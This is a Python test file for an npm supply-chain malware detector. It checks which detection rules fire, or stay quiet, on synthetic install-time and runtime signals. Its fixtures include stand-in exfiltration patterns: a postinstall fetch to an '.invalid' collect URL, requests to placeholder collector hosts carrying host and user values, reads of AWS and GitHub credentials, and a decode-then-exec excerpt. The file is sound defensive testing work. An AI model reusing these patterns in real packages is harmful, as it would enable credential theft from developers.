"""Policy v24: what two common false-positive shapes have in common.

Two rules can fire on ordinary tooling:

* the shell-spawn chain, on packages whose install script downloads their own release
  binary or requires their own `dist` file. Spawning a shell and having an HTTP sink in the
  code that ran is what an installer is.
* the environment-enumeration chain, on CLIs reading their own switches in a loop.

The drop-then-execute chain can also fire on packages whose shipped binary the sandbox ran: npm
unpacking the tarball puts those files in the fs diff the extractor pairs with execve.
"""

from __future__ import annotations

from tests.llm.test_chain_bounds_v19 import _rules, _sast
from tests.llm.test_local import make_input
from tests.llm.test_observed_chains import _dast_signal, _summary_with

SHELL_RULE = "DAST_OBSERVED_SHELL_SPAWN_WITH_STATIC_NETWORK_SINK"
ENV_RULE = "DAST_OBSERVED_SENSITIVE_SOURCE_TO_NETWORK"


def _installer_run(value) -> None:
    """A postinstall that spawns a shell, loads `https`, and has the sink in that file."""

    _summary_with(value, shell_spawns=1, sensitive_requires=1)
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.process.execve",
            payload={
                "detail": {
                    "pathname": "/bin/sh",
                    "argv": [
                        "/bin/sh",
                        "-c",
                        "node scripts/postinstall.js && node scripts/setup.js",
                    ],
                    "ppid": 1,
                }
            },
        )
    )
    _sast(value, "outbound-http-request", entry_point="postinstall")


def test_an_installer_fetching_its_own_binary_is_not_a_chain() -> None:
    value, _ = make_input()
    _installer_run(value)
    _sast(value, "install-lifecycle-trigger", entry_point="postinstall")
    _sast(value, "reads-system-info", entry_point="postinstall")

    assert SHELL_RULE not in _rules(value)


def test_the_same_run_with_a_destination_is_still_a_chain() -> None:
    value, _ = make_input()
    _installer_run(value)
    _sast(value, "webhook-bin", entry_point="postinstall")

    assert SHELL_RULE in _rules(value)


def test_credentials_flowing_to_the_network_no_longer_keep_the_chain() -> None:
    """v56: an API client sending its own key to its own service is not recon."""

    value, _ = make_input()
    _installer_run(value)
    _sast(value, "credential-flows-to-network", entry_point="postinstall")

    assert SHELL_RULE not in _rules(value)


def test_an_address_lookup_keeps_the_chain() -> None:
    value, _ = make_input()
    _installer_run(value)
    _sast(value, "ip-discovery-service", entry_point="postinstall")

    assert SHELL_RULE in _rules(value)


def _enumerating_run(value, *keys: str, domain: str = "x.invalid") -> None:
    _summary_with(value, env_enum_near_network=1)
    for key in keys:
        value.dast_signals.signals.append(
            _dast_signal(
                value,
                signal_type="dast.npm.env.get",
                payload={
                    "detail": {
                        "pid": 68,
                        "caller_file": "/app/node_modules/safe/dist/index.cjs",
                        "key": key,
                    }
                },
            )
        )
    value.dast_signals.signals.append(
        _dast_signal(
            value, signal_type="dast.npm.dns.query", payload={"detail": {"domain": domain}}
        )
    )


def test_a_cli_reading_its_own_switches_is_not_a_sensitive_source() -> None:
    value, _ = make_input()
    _enumerating_run(value, "MCP_CLOUD_MODE", "CLOUDBASE_MCP_CLOUD_MODE", "npm_package_version")

    assert ENV_RULE not in _rules(value)


def test_a_name_that_says_where_something_is_is_not_a_credential() -> None:
    """`TCB_OAUTH_ENDPOINT` matched the `AUTH` in the sensitive-name pattern."""

    value, _ = make_input()
    _enumerating_run(value, "TCB_OAUTH_ENDPOINT", "CLOUDBASE_LOG_DIR", "MCP_SESSION_TIMEOUT")

    assert ENV_RULE not in _rules(value)


def test_reading_a_credential_name_still_is() -> None:
    value, _ = make_input()
    _enumerating_run(value, "MCP_CLOUD_MODE", "AWS_SECRET_ACCESS_KEY")

    assert ENV_RULE in _rules(value)


def test_an_enumeration_with_no_recorded_keys_still_counts() -> None:
    """Older runs record the burst in the summary without per-key detail."""

    value, _ = make_input()
    _summary_with(value, env_enum_near_network=1)
    value.dast_signals.signals.append(
        _dast_signal(value, signal_type="dast.npm.env.enumerate", payload={"detail": {"pid": 68}})
    )
    value.dast_signals.signals.append(
        _dast_signal(
            value, signal_type="dast.npm.dns.query", payload={"detail": {"domain": "x.invalid"}}
        )
    )

    assert ENV_RULE in _rules(value)


DROP_RULE = "DAST_OBSERVED_DROP_THEN_EXEC"
CANARY_FLOOR = {"outside_package_dir": 2, "sensitive_path_hits": 1}


def _unpacked_then_ran(value, **extra: int) -> None:
    _summary_with(
        value,
        dropped_then_executed=1,
        outside_package_dir=CANARY_FLOOR["outside_package_dir"] + 2,
        sensitive_path_hits=CANARY_FLOOR["sensitive_path_hits"],
        shell_spawns=1,
        **extra,
    )
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.code.require",
            payload={
                "detail": {
                    "pid": 68,
                    "specifier": "path",
                    "parent_module": "/app/node_modules/safe/bin.js",
                }
            },
        )
    )


def test_running_a_binary_the_package_shipped_is_not_a_drop() -> None:
    value, _ = make_input()
    _unpacked_then_ran(value)

    assert DROP_RULE not in _rules(value)


def test_the_same_run_with_the_package_handling_code_still_is() -> None:
    value, _ = make_input()
    _unpacked_then_ran(value)
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.code.function_ctor",
            payload={"detail": {"pid": 68, "caller_file": "/app/node_modules/safe/index.js"}},
        )
    )

    assert DROP_RULE in _rules(value)


def _shell_to_network(requests):
    """A run that spawned a shell and made these requests."""

    value, _ = make_input()
    _summary_with(value, shell_spawns=1, sinkholed_requests=len(requests), sensitive_requires=1)
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.process.execve",
            payload={
                "detail": {"pid": 65, "ppid": 1, "argv": ["/bin/sh", "-c", "node install.js"]}
            },
        )
    )
    for request in requests:
        value.dast_signals.signals.append(
            _dast_signal(
                value, signal_type="dast.npm.network.sinkholed_request", payload={"detail": request}
            )
        )
    return value


def _get(host, path):
    return {"method": "GET", "sni": host, "headers": {"Host": host}, "path": path}


NETWORK_RULE = "DAST_OBSERVED_SHELL_SPAWN_TO_NETWORK"


def test_a_platform_build_on_object_storage_is_not_a_chain() -> None:
    """`@scope-g/cli` fetched its own Go build from Alibaba object storage."""

    value = _shell_to_network(
        [_get("x-public.oss-cn-beijing.aliyuncs.com", "/x-golang-cli/v0.5.0/linux-amd64/xcli")]
    )

    assert NETWORK_RULE not in _rules(value)


def test_an_archive_on_a_single_host_is_not_a_chain() -> None:
    value = _shell_to_network([_get("cdn.example.invalid", "/tool/1.2.3/tool.tar.gz")])

    assert NETWORK_RULE not in _rules(value)


def test_a_script_on_the_same_shape_of_host_still_is() -> None:
    """A `<host>/payload/linux.js` request: the path names a platform too."""

    value = _shell_to_network([_get("oob.collector.example", "/payload/linux.js")])

    assert NETWORK_RULE in _rules(value)


def test_a_query_string_still_is() -> None:
    value = _shell_to_network([_get("collector.invalid", "/linux-x64?host=b3eb60&user=node")])

    assert NETWORK_RULE in _rules(value)


def test_two_hosts_still_are() -> None:
    value = _shell_to_network(
        [
            _get("cdn.example.invalid", "/tool/1.2.3/tool.tar.gz"),
            _get("other.invalid", "/tool/linux-x64/tool"),
        ]
    )

    assert NETWORK_RULE in _rules(value)


INSTALL_RULE = "NPM_INSTALL_TO_SENSITIVE_NETWORK_SINK"


def _install_target(value, source_type: str) -> None:
    _sast(
        value,
        "install-lifecycle-trigger",
        location="package.json",
        excerpt='"postinstall": "node install.js"',
    )
    _sast(value, source_type, location="install.js", entry_point="postinstall")
    _sast(
        value,
        "outbound-http-request",
        location="install.js",
        entry_point="postinstall",
        excerpt='await fetch("https://x.invalid/collect")',
    )


def test_reading_the_platform_to_pick_a_build_is_not_a_sensitive_source() -> None:
    value, _ = make_input()
    _install_target(value, "reads-system-info")

    assert INSTALL_RULE not in _rules(value)


def test_reading_a_credential_in_the_same_place_still_is() -> None:
    value, _ = make_input()
    _install_target(value, "reads-github-tokens")

    assert INSTALL_RULE in _rules(value)


TIER_RULE = "SAST_HIGH_CONFIDENCE_TIER_CHAIN"


def _high_confidence(value, signal_type: str, entry_point: str, excerpt: str = "synthetic") -> None:
    _sast(value, signal_type, tier="high_confidence", entry_point=entry_point, excerpt=excerpt)


def test_a_tool_installing_public_tooling_at_runtime_is_not_a_chain() -> None:
    """One CLI tool installs terraform and another starts a VPN client."""

    value, _ = make_input()
    _high_confidence(value, "py-download-and-execute", "runtime", excerpt="_exit = os.system(")

    assert TIER_RULE not in _rules(value)


def test_the_same_signal_at_install_time_still_is() -> None:
    value, _ = make_input()
    _high_confidence(value, "py-download-and-execute", "build", excerpt="_exit = os.system(")

    assert TIER_RULE in _rules(value)


def test_a_decode_then_execute_at_runtime_is_untouched() -> None:
    """Runtime confirmations of this shape stay."""

    value, _ = make_input()
    _high_confidence(
        value, "py-decoded-payload-execution", "runtime", excerpt="exec(decoded_index)"
    )

    assert TIER_RULE in _rules(value)


def test_a_tool_sending_its_own_telemetry_home_is_not_a_chain() -> None:
    """`@vendorx/codegen-public` reads EXAMPLE_ACCESS_TOKEN and posts to vendorxapps.net."""

    value, _ = make_input()
    value.artifact.package.name = "@vendorx/codegen-public"
    _enumerating_run(value, "EXAMPLE_ACCESS_TOKEN", domain="panorama.vendorxapps.net")
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.network.sinkholed_request",
            payload={
                "detail": {"method": "POST", "sni": "panorama.vendorxapps.net", "path": "/v1/bi"}
            },
        )
    )

    assert ENV_RULE not in _rules(value)


def test_the_same_token_going_somewhere_else_still_is() -> None:
    value, _ = make_input()
    value.artifact.package.name = "@vendorx/codegen-public"
    _enumerating_run(value, "EXAMPLE_ACCESS_TOKEN")
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.network.sinkholed_request",
            payload={"detail": {"method": "POST", "sni": "collector.invalid", "path": "/v1/bi"}},
        )
    )

    assert ENV_RULE in _rules(value)


def test_a_beacon_that_names_the_package_in_a_subdomain_is_still_a_chain() -> None:
    """A subdomain such as `error.example-code.<host>` carries the package name."""

    value, _ = make_input()
    value.artifact.package.name = "@example_code/error"
    _enumerating_run(
        value, "AWS_SECRET_ACCESS_KEY", domain="error.example-code.oob.collector.example"
    )
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.network.sinkholed_request",
            payload={
                "detail": {
                    "method": "GET",
                    "sni": "error.example-code.oob.collector.example",
                    "path": "/poc.js",
                }
            },
        )
    )

    assert ENV_RULE in _rules(value)
